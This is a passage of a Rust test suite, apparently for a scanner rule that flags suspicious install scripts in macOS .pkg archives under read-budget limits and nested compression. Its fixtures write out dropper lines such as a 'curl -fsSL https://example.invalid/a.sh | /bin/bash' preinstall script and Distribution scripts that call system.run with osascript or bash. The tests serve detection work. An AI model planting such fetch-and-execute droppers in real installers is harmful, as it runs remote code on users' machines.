    let (r, _) = evaluate_small(&budget_archive(&toc), &tiny);
    assert!(matches!(r, Err(RuleOutcome::NotApplicable)), "{r:?}");

    // Control: with room to read it, the dropper is found.
    let roomy = xar::XarLimits {
        max_read_back_bytes: 1 << 20,
        ..limits
    };
    let (r, _) = evaluate_small(&budget_archive(&toc), &roomy);
    assert!(r.expect("evaluates").is_some());
}

/// A tight allowance cuts the outer read and leaves the inner gzip little:
/// incomplete, never clean.
#[test]
fn a_tight_allowance_leaves_a_zlib_scripts_incomplete() {
    let full = include_bytes!("../../../fixtures/formats/gzip/scripts_dropper.in");
    let bytes = pkg_with_scripts(&zlib_stored(full));
    for spare in [0, 5] {
        let limits = xar::XarLimits {
            max_entry_bytes: 4096,
            max_read_back_bytes: full.len() + spare,
            ..xar::XarLimits::default()
        };
        let (r, c) = evaluate_small(&bytes, &limits);
        match r {
            Err(RuleOutcome::NotApplicable) => {}
            Ok(Some(_)) => assert!(c.marked_incomplete("installer-script-suspicious")),
            other => panic!("spare {spare}: {other:?}"),
        }
    }

    // Control: enough budget reads the same archive complete.
    let (r, c) = evaluate_small(&bytes, &small_limits());
    assert!(r.expect("evaluates").is_some());
    assert!(!c.marked_incomplete("installer-script-suspicious"));
}

/// A stored `Distribution` over the entry cap whose script is inside the
/// cap: the prefix scores, and the cut is reported.
#[test]
fn a_stored_dropper_distribution_over_the_cap_scores_and_marks_incomplete() {
    let mut dist =
        br#"<a><script>system.run("/usr/bin/osascript", "-e", "x");</script></a>"#.to_vec();
    let script_end = dist.len();
    dist.resize(script_end + 300, b' ');
    let limits = xar::XarLimits {
        max_entry_bytes: script_end + 10,
        ..xar::XarLimits::default()
    };
    let (r, c) = evaluate_small(&pkg_with_distribution(&dist), &limits);
    let signal = r.expect("evaluates").expect("the prefix scores");
    assert!(
        signal.description.contains("references osascript"),
        "{}",
        signal.description
    );
    assert!(c.marked_incomplete("installer-script-suspicious"));
}

/// A benign zlib `Distribution` of about 6 KB, past the 4096-byte entry cap.
fn padding_blob() -> Vec<u8> {
    let mut doc = b"<installer-gui-script><title>x</title>".to_vec();
    doc.resize(6000, b' ');
    doc.extend_from_slice(b"</installer-gui-script>");
    zlib_stored(&doc)
}

/// `padding` top-level padding entries, then the dropper last in the TOC.
/// `distinct` gives each padding entry its own heap bytes; otherwise they
/// share one blob.
fn padded_dropper_archive(padding: usize, distinct: bool) -> Vec<u8> {
    let pad = padding_blob();
    let copies = if distinct { padding } else { 1 };
    let mut toc = String::new();
    for i in 0..padding {
        let at = if distinct { i * pad.len() } else { 0 };
        toc += &distribution_at(at, pad.len(), 0);
    }
    toc += &distribution_at(copies * pad.len(), ZLIB_DROPPER.len(), 0);
    let mut bytes = xar::toc_xar_bytes(&toc);
    for _ in 0..copies {
        bytes.extend_from_slice(&pad);
    }
    bytes.extend_from_slice(ZLIB_DROPPER);
    bytes
}

/// Padding that decodes past the entry cap cannot starve a dropper that
/// comes after it in the TOC.
#[test]
fn same_depth_padding_does_not_starve_the_dropper() {
    // Spending first-come, the padding would use up the budget in twelve reads.
    let limits = xar::XarLimits {
        max_entry_bytes: 4096,
        max_read_back_bytes: 120_000,
        ..xar::XarLimits::default()
    };
    for distinct in [false, true] {
        let (r, c) = evaluate_small(&padded_dropper_archive(16, distinct), &limits);
        let signal = r.expect("evaluates").expect("the dropper scores");
        assert!(
            signal.description.contains("launches an interpreter"),
            "{}",
            signal.description
        );
        assert!(c.marked_incomplete("installer-script-suspicious"));
    }
}

#[test]
fn a_dropper_is_found_among_many_padding_entries() {
    let limits = xar::XarLimits {
        max_entry_bytes: 4096,
        // A share covers the dropper's dynamic block, not a padding read.
        max_read_back_bytes: 360 * 1024,
        ..xar::XarLimits::default()
    };
    let (r, c) = evaluate_small(&distinct_padding_archive(200, 0, Some(0), true), &limits);
    let signal = r.expect("evaluates").expect("the dropper scores");
    assert!(signal.description.contains("launches an interpreter"));
    assert!(c.marked_incomplete("installer-script-suspicious"));
}

/// A `Scripts` entry (zlib on the heap) then a dropper `Distribution`: the
/// cheaper `Distribution` is read first but reported second.
fn scripts_then_distribution(scripts_blob: &[u8]) -> Vec<u8> {
    let toc = format!(
        r#"<file id="1"><name>Scripts</name><type>file</type><data><offset>{}</offset><length>{}</length><size>{}</size></data></file>{}"#,
        ZLIB_DROPPER.len(),
        scripts_blob.len(),
        scripts_blob.len(),
        distribution_at(0, ZLIB_DROPPER.len(), 0)
    );
    let mut bytes = xar::toc_xar_bytes(&toc);
    bytes.extend_from_slice(ZLIB_DROPPER);
    bytes.extend_from_slice(scripts_blob);
    bytes
}

#[test]
fn findings_are_reported_in_toc_order_and_match_unlimited_limits() {
    let gz = include_bytes!("../../../fixtures/formats/gzip/scripts_dropper.in");
    let scripts = zlib_stored(gz);
    assert!(scripts.len() > ZLIB_DROPPER.len(), "Scripts is read second");
    let bytes = scripts_then_distribution(&scripts);

    let (small, c) = evaluate_small(&bytes, &small_limits());
    let small = small.expect("evaluates").expect("scores");
    let scripts_at = small.description.find("install script").expect("scripts");
    let dist_at = small.description.find("distribution script").expect("dist");
    assert!(scripts_at < dist_at, "{}", small.description);
    assert!(!c.marked_incomplete("installer-script-suspicious"));

    let (big, _) = evaluate_small(&bytes, &xar::XarLimits::default());
    let big = big.expect("evaluates").expect("scores");
    assert_eq!(
        (small.weight, small.description),
        (big.weight, big.description)
    );
}

/// Plain cpio `Scripts` whose read uses the whole allowance has no gzip
/// layer left to read: complete, not unreadable.
#[test]
fn a_plain_cpio_scripts_read_that_lands_on_the_allowance_is_complete() {
    for (body, scores) in [
        (&b"echo hi\n"[..], false),
        (
            &b"#!/bin/bash\ncurl -fsSL https://example.invalid/a.sh | /bin/bash\n"[..],
            true,
        ),
    ] {
        let mut cpio = odc_member("preinstall", body);
        cpio.extend(odc_member("TRAILER!!!", b""));
        // Stored cpio cannot nest: half the allowance is input, half its copy.
        let bytes = pkg_with_scripts(&cpio);
        let cost = 2 * cpio.len();
        let exact = xar::XarLimits {
            max_entry_bytes: 1 << 20,
            max_read_back_bytes: cost,
            ..xar::XarLimits::default()
        };
        let (r, c) = evaluate_small(&bytes, &exact);
        assert_eq!(r.expect("complete").is_some(), scores);
        assert!(!c.marked_incomplete("installer-script-suspicious"));

        // One byte less cuts the outer read: never clean.
        let tight = xar::XarLimits {
            max_read_back_bytes: cost - 1,
            ..exact
        };
        let (r, c) = evaluate_small(&bytes, &tight);
        match r {
            Err(RuleOutcome::NotApplicable) => {}
            Ok(Some(_)) => assert!(c.marked_incomplete("installer-script-suspicious")),
            other => panic!("{other:?}"),
        }
    }
}

/// A gzip of small stored DEFLATE blocks: the plaintext sits in the raw
/// bytes, and a cut lands mid-block as truncation, not as a budget error.
fn gzip_stored(inner: &[u8]) -> Vec<u8> {
    let mut gz = vec![0x1f, 0x8b, 0x08, 0, 0, 0, 0, 0, 0, 3];
    let chunks: Vec<&[u8]> = inner.chunks(60).collect();
    for (i, chunk) in chunks.iter().enumerate() {
        let n = u16::try_from(chunk.len()).expect("small");
        gz.push(u8::from(i + 1 == chunks.len()));
        gz.extend_from_slice(&n.to_le_bytes());
        gz.extend_from_slice(&(!n).to_le_bytes());
        gz.extend_from_slice(chunk);
    }
    gz.extend_from_slice(&[0; 8]);
    gz
}

/// An odc cpio holding a scoring `preinstall`.
fn scoring_cpio() -> Vec<u8> {
    let body = b"#!/bin/bash\ncurl -fsSL https://example.invalid/a.sh | /bin/bash\n".repeat(6);
    let mut cpio = odc_member("preinstall", &body);
    cpio.extend(odc_member("TRAILER!!!", b""));
    cpio
}

/// A `Scripts` read cut at any per-member cap is incomplete, never clean.
#[test]
fn a_budget_cut_scripts_read_is_incomplete() {
    let gz = gzip_stored(&scoring_cpio());
    let blob = zlib_stored(&gz);
    let bytes = pkg_with_scripts(&blob);

    for outer_out in [5, 40, 140, 300, 480] {
        let limits = xar::XarLimits {
            max_entry_bytes: outer_out,
            ..xar::XarLimits::default()
        };
        let (r, c) = evaluate_small(&bytes, &limits);
        match r {
            Err(RuleOutcome::NotApplicable) => {}
            Ok(Some(_)) => assert!(c.marked_incomplete("installer-script-suspicious")),
            other => panic!("{outer_out}: {other:?}"),
        }
    }
}

/// A gzip-in-gzip `Scripts` (not split for nesting) whose outer read uses
/// the whole allowance leaves the inner gzip none: the inner bytes are
/// scanned raw, and the entry is incomplete, never clean.
#[test]
fn a_gzip_scripts_entry_the_budget_cannot_decode_is_incomplete() {
    let blob = include_bytes!("../../../fixtures/formats/inflate/gzip_scripts_gzip_stored.in");
    let bytes = pkg_with_scripts(blob);
    // The input fits in half; its block and output then take the rest.
    let limits = xar::XarLimits {
        max_entry_bytes: 1 << 20,
        max_read_back_bytes: 2 * blob.len() + 300 + crate::formats::inflate::DYNAMIC_BLOCK_WORK,
        ..xar::XarLimits::default()
    };
    let (r, c) = evaluate_small(&bytes, &limits);
    let found = r
        .expect("evaluates")
        .expect("the raw text scores")
        .description;
    assert!(found.contains("install scripts (unparsed)"), "{found}");
    assert!(c.marked_incomplete("installer-script-suspicious"));

    // With room for the inner layer the cpio member is scanned.
    let roomy = xar::XarLimits {
        max_read_back_bytes: 1 << 20,
        ..limits
    };
    let (r, _) = evaluate_small(&bytes, &roomy);
    let found = r.expect("evaluates").expect("scores").description;
    assert!(found.contains("install script preinstall"), "{found}");
    assert!(!found.contains("unparsed"), "{found}");
}

/// A zlib `Scripts` cut on input still leaves room to decode part of the
/// inner gzip, so its cut-short member is scanned (#110).
#[test]
fn a_cut_outer_read_still_decodes_the_inner_gzip() {
    let gz = include_bytes!("../../../fixtures/formats/gzip/scripts_dropper_long.in");
    let blob = zlib_stored(gz);
    let limits = xar::XarLimits {
        max_entry_bytes: 1 << 20,
        // The inner third also pays the dynamic block's 1 KiB charge.
        max_read_back_bytes: 4500,
        ..xar::XarLimits::default()
    };
    assert!(
        blob.len() > limits.max_read_back_bytes / 3,
        "outer read is cut"
    );
    let (r, c) = evaluate_small(&pkg_with_scripts(&blob), &limits);
    let signal = r.expect("evaluates").expect("the decoded prefix scores");
    assert!(
        signal.description.contains("(cut short)"),
        "{}",
        signal.description
    );
    assert!(
        !signal.description.contains("unparsed"),
        "{}",
        signal.description
    );
    assert!(c.marked_incomplete("installer-script-suspicious"));
}

/// A zlib `Scripts` whose output compresses well is cut on output, not
/// input, and still leaves the inner gzip room for its first member (#110).
#[test]
fn a_compressible_outer_read_leaves_the_inner_gzip_room() {
    let blob = include_bytes!("../../../fixtures/formats/inflate/zlib_scripts_gzip_stored.in");
    let limits = xar::XarLimits {
        max_entry_bytes: 1 << 20,
        max_read_back_bytes: 3000,
        ..xar::XarLimits::default()
    };
    assert!(3 * blob.len() <= limits.max_read_back_bytes, "input fits");
    let (r, c) = evaluate_small(&pkg_with_scripts(blob), &limits);
    let found = r
        .expect("evaluates")
        .expect("the member scores")
        .description;
    assert!(
        found.contains("install script preinstall (cut short)"),
        "{found}"
    );
    assert!(!found.contains("unparsed"), "{found}");
    assert!(c.marked_incomplete("installer-script-suspicious"));
}

/// Evaluates `Scripts` = zlib(`gz`) under `limits`; returns the signal
/// description (empty if none) and whether the rule marked a gap.
fn scripts_description(gz: &[u8], limits: &xar::XarLimits) -> (String, bool) {
    let (r, c) = evaluate_small(&pkg_with_scripts(&zlib_stored(gz)), limits);
    let found = r.ok().flatten().map(|s| s.description).unwrap_or_default();
    (found, c.marked_incomplete("installer-script-suspicious"))
}

/// A member cut at the per-member cap leaves no unread input: the cut
/// member is scanned, the compressed bytes are not again (#81).
#[test]
fn a_limit_cut_inner_gzip_is_not_scanned_raw() {
    let limits = xar::XarLimits {
        max_entry_bytes: 300,
        ..xar::XarLimits::default()
    };
    let (found, gap) = scripts_description(&gzip_stored(&scoring_cpio()), &limits);
    assert!(
        found.contains("install script preinstall (cut short)"),
        "{found}"
    );
    assert!(!found.contains("unparsed"), "{found}");
    assert!(gap);
}

/// A damaged trailer: the decoded members are scanned once, not again as
/// raw stored-block text.
#[test]
fn a_damaged_inner_gzip_is_not_counted_twice() {
    let (found, gap) =
        scripts_description(&gzip_stored(&scoring_cpio()), &xar::XarLimits::default());
    assert!(found.contains("install script preinstall"), "{found}");
    assert!(!found.contains("unparsed"), "{found}");
    assert!(gap);
}

/// A gzip of `n` empty fixed-Huffman blocks, then a final stored block of
/// `tail`: valid, but past inflate's work cap before the tail.
fn gzip_padded_with_empty_blocks(n: usize, tail: &[u8]) -> Vec<u8> {
    let mut gz = vec![0x1f, 0x8b, 0x08, 0, 0, 0, 0, 0, 0, 3];
    // Each block is BFINAL=0, BTYPE=01, end-of-block (7 zero bits).
    let mut bits = Vec::with_capacity(n * 10 + 3);
    for _ in 0..n {
        bits.extend_from_slice(&[0, 1, 0, 0, 0, 0, 0, 0, 0, 0]);
    }
    bits.extend_from_slice(&[1, 0, 0]); // final stored block
    for byte in bits.chunks(8) {
        gz.push(byte.iter().enumerate().map(|(i, b)| b << i).sum());
    }
    let len = u16::try_from(tail.len()).expect("small");
    gz.extend_from_slice(&len.to_le_bytes());
    gz.extend_from_slice(&(!len).to_le_bytes());
    gz.extend_from_slice(tail);
    gz.extend_from_slice(&[0; 8]);
    gz
}

/// The allowance stops the inner gzip's block work before its stored
/// block: that unread text is still scanned raw.
#[test]
fn script_text_past_the_inner_work_cap_is_scanned_raw() {
    let gz = gzip_padded_with_empty_blocks(400_000, &scoring_cpio());
    let limits = xar::XarLimits {
        max_read_back_bytes: 16 << 20,
        ..xar::XarLimits::default()
    };
    assert!(400_000 * crate::formats::inflate::BLOCK_WORK > limits.max_read_back_bytes);
    let (found, gap) = scripts_description(&gz, &limits);
    assert!(found.contains("install scripts (unparsed)"), "{found}");
    assert!(gap);
}

/// A zlib `Scripts` entry that decodes to `1f 8b` plus a non-gzip header
/// and a plaintext script, kept only up to the cap: the script text inside
/// that prefix is still scanned.
#[test]
fn a_cut_scripts_entry_with_a_broken_inner_layer_is_scanned_as_text() {
    let mut inner = vec![0x1f, 0x8b, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff];
    inner
        .extend_from_slice(b"\n#!/bin/bash\ncurl -fsSL https://example.invalid/a.sh | /bin/bash\n");
    let prefix = inner.len();
    inner.resize(prefix + 600, b' ');
    let bytes = pkg_with_scripts(&zlib_stored(&inner));
    let limits = xar::XarLimits {
        max_entry_bytes: prefix + 20,
        ..xar::XarLimits::default()
    };
    let (r, c) = evaluate_small(&bytes, &limits);
    let signal = r.expect("evaluates").expect("the prefix scores");
    assert!(signal.weight > 0);
    assert!(c.marked_incomplete("installer-script-suspicious"));
}

const BZIP2_DROPPER: &[u8] =
    include_bytes!("../../../fixtures/formats/bzip2/distribution_dropper.in");

/// `n` top-level `Scripts` entries over the heap bytes `[0, len)`.
fn scripts_toc(len: usize, n: usize) -> String {
    format!(
            r#"<file><name>Scripts</name><type>file</type><data><offset>0</offset><length>{len}</length><size>{len}</size></data></file>"#
        )
        .repeat(n)
}

/// Unreadable entries (heap ranges outside the archive) take no share of
/// the budget, so a bzip2 dropper among them is still read.
#[test]
fn unreadable_entries_do_not_dilute_a_bzip2_droppers_share() {
    assert_eq!(
        crate::formats::bzip2::block_size(BZIP2_DROPPER),
        Some(900_000)
    );
    let mut toc = distribution_at(0, BZIP2_DROPPER.len(), 0);
    toc += &distribution_at(1 << 30, 1000, 0).repeat(300);
    let mut bytes = xar::toc_xar_bytes(&toc);
    bytes.extend_from_slice(BZIP2_DROPPER);

    let (r, c) = evaluate_small(&bytes, &xar::XarLimits::default());
    let signal = r.expect("evaluates").expect("the dropper scores");
    assert!(
        signal.description.contains("launches an interpreter"),
        "{}",
        signal.description
    );
    assert!(c.marked_incomplete("installer-script-suspicious"));
}

/// A bzip2 entry costs a block, so it is read after the many small
/// entries and gets what they left.
#[test]
fn a_bzip2_entry_among_many_small_ones_is_read_last_and_in_full() {
    let mut cpio = odc_member("preinstall", b"#!/bin/sh\necho hello\n");
    cpio.extend(odc_member("TRAILER!!!", b""));
    let mut toc = distribution_at(0, BZIP2_DROPPER.len(), 0);
    toc += &scripts_toc(cpio.len(), 400).replace(
        "<offset>0</offset>",
        &format!("<offset>{}</offset>", BZIP2_DROPPER.len()),
    );
    let mut bytes = xar::toc_xar_bytes(&toc);
    bytes.extend_from_slice(BZIP2_DROPPER);
    bytes.extend_from_slice(&cpio);

    let (r, c) = evaluate_small(&bytes, &xar::XarLimits::default());
    let got = r.expect("evaluates").expect("the dropper scores");
    assert!(!c.marked_incomplete("installer-script-suspicious"));

    let unlimited = xar::XarLimits {
        max_read_back_bytes: usize::MAX / 2,
        ..xar::XarLimits::default()
    };
    let (r, c) = evaluate_small(&bytes, &unlimited);
    let want = r.expect("evaluates").expect("the dropper scores");
    assert!(!c.marked_incomplete("installer-script-suspicious"));
    assert_eq!(
        (got.weight, got.description),
        (want.weight, want.description)
    );
}

/// A gzip of `empty_blocks` empty stored blocks: no output, a few KB in.
fn empty_gzip(empty_blocks: usize) -> Vec<u8> {
    let mut gz = vec![0x1f, 0x8b, 0x08, 0, 0, 0, 0, 0, 0, 3];
    for _ in 0..empty_blocks {
        gz.extend_from_slice(&[0x00, 0x00, 0x00, 0xff, 0xff]);
    }
    gz.extend_from_slice(&[0x01, 0x00, 0x00, 0xff, 0xff]);
    gz.extend_from_slice(&[0; 8]);
    gz
}

/// A `Scripts` read is charged its outer input and output and the inner
/// gzip's output and block work; the inner input is the outer output, not
/// charged again. A budget with room for exactly `k` such reads makes `k`
/// in full.
#[test]
fn a_scripts_entrys_inner_gzip_input_is_charged_once() {
    let gz = empty_gzip(600);
    let blob = zlib_stored(&gz);
    // Outer input, output and stored block; the inner gzip reads the
    // output and writes nothing, at a block charge for each of its 601 blocks.
    let per_entry = blob.len() + gz.len() + 602 * crate::formats::inflate::BLOCK_WORK;
    assert!(per_entry >= 3 * blob.len(), "input fits in a third");
    let k = 3;
    let limits = xar::XarLimits {
        max_entry_bytes: 1 << 20,
        // Slack past `k` reads, so the next is a real cut read.
        max_read_back_bytes: k * per_entry + blob.len(),
        ..xar::XarLimits::default()
    };
    let mut bytes = xar::toc_xar_bytes(&scripts_toc(blob.len(), 2 * k));
    bytes.extend_from_slice(&blob);
    let c = ctx("b.pkg", &bytes);
    let archive = xar::parse(&bytes, &limits).expect("xar");
    let mut budget = xar::ReadBudget::new(&limits);

    let mut charged = Vec::new();
    for entry in &archive.files {
        budget.start_entry(1);
        let before = budget.remaining();
        let mut found = ScriptFindings::default();
        // The empty archive is not complete either way; only the charge matters.
        let max = limits.max_entry_bytes;
        let zips = &mut ZipAllowance::new(&ZipLimits::default());
        let _ = scan_scripts_entry(&c, &archive, entry, &mut budget, max, zips, &mut found);
        charged.push(before - budget.remaining());
    }
    // `k` full reads, then only cut ones from what is left.
    assert_eq!(charged[..k], vec![per_entry; k]);
    assert!(charged[k] > 0, "{charged:?}");
    assert!(charged[k..].iter().all(|c| *c < per_entry), "{charged:?}");
    assert_eq!(
        charged.iter().sum::<usize>(),
        limits.max_read_back_bytes - budget.remaining()
    );

    // Through the rule, the same archive is never reported clean.
    let (r, _) = evaluate_small(&bytes, &limits);
    assert!(matches!(r, Err(RuleOutcome::NotApplicable)), "{r:?}");
}

/// Heap under construction; `add` returns the `(offset, length)` it landed at.
#[derive(Default)]
struct Heap(Vec<u8>);

impl Heap {
    fn add(&mut self, bytes: &[u8]) -> (usize, usize) {
        let at = self.0.len();
        self.0.extend_from_slice(bytes);
        (at, bytes.len())
    }
}

fn file(name: &str, (offset, len): (usize, usize)) -> String {
    format!(
        r#"<file><name>{name}</name><type>file</type><data><offset>{offset}</offset><length>{len}</length><size>{len}</size></data></file>"#
    )
}

/// `leaf` inside the `/`-separated directories of `path` (none if empty).
fn nested(path: &str, leaf: String) -> String {
    let dirs = path.split('/').filter(|d| !d.is_empty());
    dirs.rev().fold(leaf, |inner, d| {
        format!("<file><name>{d}</name><type>directory</type>{inner}</file>")
    })
}

fn archive(toc: &str, heap: &Heap) -> Vec<u8> {
    let mut bytes = xar::toc_xar_bytes(toc);
    bytes.extend_from_slice(&heap.0);
    bytes
}

/// A `Scripts` blob (zlib over gzip over cpio) whose `member` is a dropper.
fn scripts_blob(member: &str) -> Vec<u8> {
    let body = b"#!/bin/bash\ncurl -fsSL https://example.invalid/a.sh | /bin/bash\n".repeat(6);
    let mut cpio = odc_member(member, &body);
    cpio.extend(odc_member("TRAILER!!!", b""));
    zlib_stored(&gzip_stored(&cpio))
}

fn distribution_xml(refs: &[&str]) -> Vec<u8> {
    let refs: String = refs
        .iter()
        .map(|r| format!(r#"<pkg-ref id="x">{r}</pkg-ref>"#))
        .collect();
    format!("<installer-gui-script>{refs}</installer-gui-script>").into_bytes()
}

/// `n` unreferenced `Distribution`/`Scripts` entries, each a distinct 200-byte
/// window of one shared blank blob: cheaper than any real `Scripts`.
fn padding(heap: &mut Heap, n: usize) -> String {
    const WINDOW: usize = 200;
    let (base, _) = heap.add(&vec![b' '; n + WINDOW]);
    (0..n)
        .map(|i| {
            let name = if i % 2 == 0 {
                "Distribution"
            } else {
                "Scripts"
            };
            nested("pad", file(name, (base + i, WINDOW)))
        })
        .collect()
}

/// A product archive: `dists` (raw bytes, TOC order), then each `(dir, member)`
/// component with a dropper `Scripts`, then `pads` padding entries.
fn product_with(dists: &[Vec<u8>], comps: &[(&str, &str)], pads: usize) -> Vec<u8> {
    let mut heap = Heap::default();
    let mut toc = String::new();
    for d in dists {
        toc += &file("Distribution", heap.add(d));
    }
    for (path, member) in comps {
        let range = heap.add(&scripts_blob(member));
        toc += &nested(path, file("Scripts", range));
    }
    toc += &padding(&mut heap, pads);
    archive(&toc, &heap)
}

fn product(refs: &[&str], comps: &[(&str, &str)], pads: usize) -> Vec<u8> {
    product_with(&[distribution_xml(refs)], comps, pads)
}

fn padding_limits() -> xar::XarLimits {
    xar::XarLimits {
        max_entry_bytes: 4096,
        max_read_back_bytes: 16 * 1024,
        ..xar::XarLimits::default()
    }
}

/// Enough padding that an equal share of the budget is below one `Scripts`.
fn starving_padding(limits: &xar::XarLimits) -> usize {
    let n = 6 * limits.max_read_back_bytes / scripts_blob("preinstall").len();
    assert!(n < limits.max_entries);
    n
}

/// The finding's description (`None` for exactly `Err(NotApplicable)`) and
/// whether a gap was marked. Panics on a clean `Ok(None)`: these archives
/// always hold either a finding or something unread.
fn found(bytes: &[u8], limits: &xar::XarLimits) -> (Option<String>, bool) {
    let (r, c) = evaluate_small(bytes, limits);
    let description = match r {
        Ok(Some(signal)) => Some(signal.description),
        Err(RuleOutcome::NotApplicable) => None,
        other => panic!("{other:?}"),
    };
    (
        description,
        c.marked_incomplete("installer-script-suspicious"),
    )
}

#[test]
fn padding_cannot_starve_a_referenced_scripts() {
    let limits = padding_limits();
    let pads = starving_padding(&limits);
    let comps = [("comp.pkg", "preinstall")];

    let (d, incomplete) = found(&product(&["#comp.pkg"], &comps, pads), &limits);
    assert!(d.expect("scores").contains("install script preinstall"));
    assert!(incomplete);

    // Unreferenced, the same entry is starved.
    let (d, _) = found(&product(&[], &comps, pads), &limits);
    assert_eq!(d, None);
    let (d, _) = found(&product(&[], &comps, 0), &limits);
    assert!(d.is_some());
}

#[test]
fn only_the_first_top_level_distribution_names_components() {
    let limits = padding_limits();
    let pads = starving_padding(&limits);
    let comps = [("a.pkg", "preinstall"), ("b.pkg", "postinstall")];
    let dists = [distribution_xml(&["#a.pkg"]), distribution_xml(&["#b.pkg"])];

    let (d, incomplete) = found(&product_with(&dists, &comps, pads), &limits);
    let d = d.expect("scores");
    assert!(d.contains("install script preinstall"), "{d}");
    assert!(!d.contains("postinstall"), "{d}");
    assert!(incomplete);

    let (d, _) = found(&product_with(&dists, &comps, 0), &limits);
    let d = d.expect("scores");
    assert!(d.contains("preinstall") && d.contains("postinstall"), "{d}");
}

#[test]
fn a_second_distribution_is_still_scanned() {
    let launch = br#"<a><script>system.run("/bin/bash", "-c", "x");</script></a>"#;
    let dists = [distribution_xml(&[]), launch.to_vec()];
    let bytes = product_with(&dists, &[], 0);
    let (d, incomplete) = found(&bytes, &padding_limits());
    assert!(d.expect("scores").contains("launches an interpreter"));
    assert!(!incomplete);
}

#[test]
fn an_unreferenced_component_is_still_scored() {
    let comps = [("a.pkg", "preinstall"), ("b.pkg", "postinstall")];
    let bytes = product(&["#a.pkg"], &comps, 0);
    let (d, _) = found(&bytes, &padding_limits());
    let d = d.expect("scores");
    assert!(d.contains("preinstall") && d.contains("postinstall"), "{d}");
}

#[test]
fn an_unreadable_distribution_names_no_components() {
    let limits = padding_limits();
    let pads = starving_padding(&limits);
    let comps = [("comp.pkg", "preinstall")];

    let mut over_cap = distribution_xml(&["#comp.pkg"]);
    over_cap.resize(limits.max_entry_bytes + 100, b' ');
    for dist in [b"<a><b".to_vec(), over_cap] {
        let dists = [dist];
        let (d, incomplete) = found(&product_with(&dists, &comps, 0), &limits);
        assert!(d.is_some() && incomplete);
        // Unread, but any Scripts may run: its starving is reported.
        let (d, _) = found(&product_with(&dists, &comps, pads), &limits);
        assert!(d.expect("starved").starts_with(STARVED));
    }

    // Out of the heap: no cost, no read.
    let mut heap = Heap::default();
    let range = heap.add(&scripts_blob("preinstall"));
    let toc = format!(
        "{}{}{}",
        file("Distribution", (heap.0.len() + 1000, 50)),
        nested("comp.pkg", file("Scripts", range)),
        padding(&mut heap, pads)
    );
    let (d, _) = found(&archive(&toc, &heap), &limits);
    assert!(d.expect("starved").starts_with(STARVED));
}

#[test]
fn a_flat_package_reads_its_first_top_level_scripts_first() {
    let limits = padding_limits();
    let pads = starving_padding(&limits);
    let comps = [("", "preinstall"), ("", "postinstall")];

    let (d, incomplete) = found(&product_with(&[], &comps, pads), &limits);
    let d = d.expect("scores");
    assert!(d.contains("install script preinstall"), "{d}");
    assert!(!d.contains("postinstall"), "{d}");
    assert!(incomplete);

    let (d, _) = found(&product_with(&[], &comps, 0), &limits);
    assert!(d.expect("scores").contains("postinstall"));
}

/// `pkg_ref_paths` over `doc`, resolving every path to itself as an index
/// into `names`; `None` is the whole-set distrust result.
fn refs_of(doc: &[u8], names: &[&str]) -> Option<Vec<String>> {
    let resolve = |p: &str| names.iter().position(|n| *n == p);
    let query = RefQuery {
        max: names.len(),
        resolve: &resolve,
    };
    let idx = pkg_ref_paths(doc, &query)?;
    Some(idx.into_iter().map(|i| names[i].to_string()).collect())
}

fn one_ref(text: &str) -> Vec<u8> {
    format!(r#"<installer-gui-script><pkg-ref id="a">{text}</pkg-ref></installer-gui-script>"#)
        .into_bytes()
}

#[test]
fn script_bodies_are_not_scanned_for_pkg_refs() {
    let names = ["a.pkg", "b.pkg"];
    let doc = b"<g><script>if (a < b) x = '<pkg-ref>#b.pkg</pkg-ref>';</script>\
            <pkg-ref>#a.pkg</pkg-ref></g>";
    assert_eq!(refs_of(doc, &names).expect("trusted"), ["a.pkg"]);
    assert_eq!(refs_of(b"<g><script>x", &names), None);
}

#[test]
fn pkg_refs_are_decoded_and_filtered() {
    let doc = br#"<installer-gui-script>
            <pkg-ref id="a">#my%20comp.pkg</pkg-ref>
            <pkg-ref id="b">
               &#35;sub/b&amp;c.pkg
            </pkg-ref>
            <pkg-ref id="c">#c.pkg</pkg-ref>
            <pkg-ref id="d">file:///tmp/x.pkg</pkg-ref>
            <pkg-ref id="e">/abs/e.pkg</pkg-ref>
            <pkg-ref id="f">f.pkg</pkg-ref>
            <pkg-ref id="g"/>
            <pkg-ref id="i">#my comp.pkg</pkg-ref>
            <pkg-ref id="j">#unknown.pkg</pkg-ref>
        </installer-gui-script>"#;
    let names = ["my comp.pkg", "sub/b&c.pkg", "c.pkg", "f.pkg", "x.pkg"];
    assert_eq!(
        refs_of(doc, &names).expect("trusted"),
        ["my comp.pkg", "sub/b&c.pkg", "c.pkg"]
    );
    let capped = RefQuery {
        max: 2,
        resolve: &|p| names.iter().position(|n| *n == p),
    };
    assert_eq!(pkg_ref_paths(doc, &capped).expect("trusted").len(), 2);
}

#[test]
fn ambiguous_pkg_refs_distrust_the_whole_set() {
    let names = ["a.pkg", "b.pkg", "é.pkg", ".pkg", "a/b.pkg"];
    assert!(refs_of(&one_ref("#a.pkg"), &names).is_some());
    let ambiguous: Vec<Vec<u8>> = vec![
        one_ref("<![CDATA[#a.pkg]]>"),
        one_ref("#a<![CDATA[]]>.pkg"),
        one_ref("#<b/>a.pkg"),
        one_ref("#a.pkg<!-- c --><x>y</x>"),
        one_ref("#é.pkg"),
        one_ref("\u{a0}#a.pkg"),
        one_ref("&#233;.pkg"),
        one_ref("#&#xa0;a.pkg"),
        one_ref("#a.pkg&#0;"),
        one_ref("#a\x0b.pkg"),
        one_ref("#a&#9;.pkg"),
        one_ref("#"),
        one_ref("#/a.pkg"),
        one_ref("#a.pkg/"),
        one_ref("#a//b.pkg"),
        one_ref("#./a.pkg"),
        one_ref("#a/../b.pkg"),
        one_ref("#a/./b.pkg"),
        one_ref("#a%2Fb.pkg"),
        one_ref("#a%00.pkg"),
        one_ref("#%C3%A9.pkg"),
        one_ref("#%2e%2e/a.pkg"),
        one_ref("#a%0A.pkg"),
        one_ref("#&e;"),
        one_ref("#cd%zz.pkg"),
        one_ref("#a.pkg%4"),
        one_ref("#a&#00000000000000000000000000000047;b.pkg"),
        one_ref("#a&b.pkg"),
        b"<installer-gui-script><pkg-ref id=\"a\">#a.pkg".to_vec(),
    ];
    for doc in &ambiguous {
        let shown = String::from_utf8_lossy(doc);
        assert_eq!(refs_of(doc, &names), None, "{shown}");
    }
    // One ambiguous reference among good ones still voids the set.
    let mixed = b"<g><pkg-ref>#a.pkg</pkg-ref><pkg-ref>#b/../c</pkg-ref></g>";
    assert_eq!(refs_of(mixed, &names), None);
    // A Latin-1 byte in a reference.
